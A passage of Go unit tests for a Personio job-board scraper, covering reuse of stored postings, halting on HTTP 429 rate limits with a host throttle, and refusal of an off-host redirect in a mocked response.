	for srcutil.RefreshTurn("1001", srcutil.Day(day)) {
		day = day.Add(24 * time.Hour)
	}
	s, d := newSourceWith(map[string]srctest.Reply{
		feedEndpoint:   {Status: 404},
		searchEndpoint: {Status: 200, Body: []byte(searchBody)},
		"https://deskbird.jobs.personio.com/job/1003": {Status: 200, Body: []byte(page1003)},
	}, Options{
		Stored: func(sources.Board) []posting.Posting { return []posting.Posting{stored1001} },
		DropListed: func(p posting.Posting) bool {
			return p.Title == "Drop Me"
		},
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
	})
	s.now = func() time.Time { return day }

	got, err := s.List(context.Background(), board)
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 2 {
		t.Fatalf("got %d postings, want 2: %+v", len(got), got)
	}
	if got[0].Key != "ps:deskbird:1001" || got[0].Description != "Stored description from prior run" || !got[0].SeenAt.Equal(day) {
		t.Errorf("reused posting = %+v", got[0])
	}
	if got[1].Key != "ps:deskbird:1003" || !strings.Contains(got[1].Description, "Fresh body 1003") {
		t.Errorf("fetched posting = %+v", got[1])
	}
	if stats.Reused != 1 || stats.Prefiltered != 1 || stats.Fetched != 1 {
		t.Errorf("stats = %+v, want Reused=1 Prefiltered=1 Fetched=1", stats)
	}
	// Only /xml?language=en, /search.json, and /job/1003 should be requested.
	if len(d.URLs()) != 3 {
		t.Fatalf("requests = %v, want 3", d.URLs())
	}
}

func TestDetailRateLimitStopsImmediatelyWithHostThrottle(t *testing.T) {
	searchBody := `[
		{"id": 2001, "name": "Reused Role", "office": "Berlin"},
		{"id": 2002, "name": "Rate Limited Role", "office": "Berlin"},
		{"id": 2003, "name": "Never Requested Role", "office": "Berlin"}
	]`
	stored2001 := posting.Posting{
		Key:         "ps:deskbird:2001",
		ATS:         posting.Personio,
		Company:     "deskbird",
		Title:       "Reused Role",
		Location:    "Berlin",
		URL:         "https://deskbird.jobs.personio.com/job/2001",
		Description: "Already stored",
	}
	day := fixedNow
	for srcutil.RefreshTurn("2001", srcutil.Day(day)) {
		day = day.Add(24 * time.Hour)
	}
	var stats srcutil.DetailStats
	s, d := newSourceWith(map[string]srctest.Reply{
		feedEndpoint:   {Status: 404},
		searchEndpoint: {Status: 200, Body: []byte(searchBody)},
		"https://deskbird.jobs.personio.com/job/2002": {Status: 429, Header: http.Header{"Retry-After": {"600"}}},
		"https://deskbird.jobs.personio.com/job/2003": {Status: 200, Body: []byte(`<html><body>Should never be fetched</body></html>`)},
	}, Options{
		Stored: func(sources.Board) []posting.Posting { return []posting.Posting{stored2001} },
		Report: func(_ sources.Board, st srcutil.DetailStats) { stats = st },
	})
	s.now = func() time.Time { return day }

	th := srcutil.NewHostThrottle(nil, func() time.Time { return day })
	ctx := srcutil.WithHostThrottle(context.Background(), th)

	got, err := s.List(ctx, board)
	if err != nil {
		t.Fatalf("expected partial listing on detail 429 with reused row, got err: %v", err)
	}
	if len(got) != 1 || got[0].Key != "ps:deskbird:2001" {
		t.Fatalf("got %+v, want only reused 2001", got)
	}
	if stats.Reused != 1 || stats.Unanswered != 2 {
		t.Errorf("stats = %+v, want Reused=1 Unanswered=2", stats)
	}
	for _, u := range d.URLs() {
		if strings.HasSuffix(u, "/job/2003") {
			t.Fatalf("request to /job/2003 should not have been sent after 429: %v", d.URLs())
		}
	}
	// Verify HostThrottle now reports the host blocked for subsequent requests.
	if err := srcutil.HostBlocked(ctx, "deskbird.jobs.personio.com", http.MethodGet, "https://deskbird.jobs.personio.com/job/2003"); !errors.Is(err, srcutil.ErrRateLimited) {
		t.Errorf("HostBlocked = %v, want ErrRateLimited", err)
	}
}

func TestDetailOffHostRedirectRefused(t *testing.T) {
	searchBody := `[{"id": 3001, "name": "Role", "office": "Berlin"}]`
	d := srctest.NewFunc(func(r srctest.Request) (srctest.Reply, bool) {
		switch r.URL {
		case feedEndpoint:
			return srctest.Reply{Status: 404}, true
		case searchEndpoint:
			return srctest.Reply{Status: 200, Body: []byte(searchBody)}, true
		case "https://deskbird.jobs.personio.com/job/3001":
			return srctest.Reply{Status: 302, Header: http.Header{"Location": {"https://evil.example/job/3001"}}}, true
		default:
			return srctest.Reply{}, false
		}
	})
	s := NewWith(d, Options{Wait: noSleep}).(*source)
	s.now = func() time.Time { return fixedNow }
	got, err := s.List(context.Background(), board)
	if err == nil || got != nil {
		t.Fatalf("got %v, %v; want error on 302 redirect", got, err)
	}
	var se *egress.StatusError
	if !errors.As(err, &se) || se.Code != 302 {
		t.Fatalf("err = %v, want 302 status error", err)
	}
}
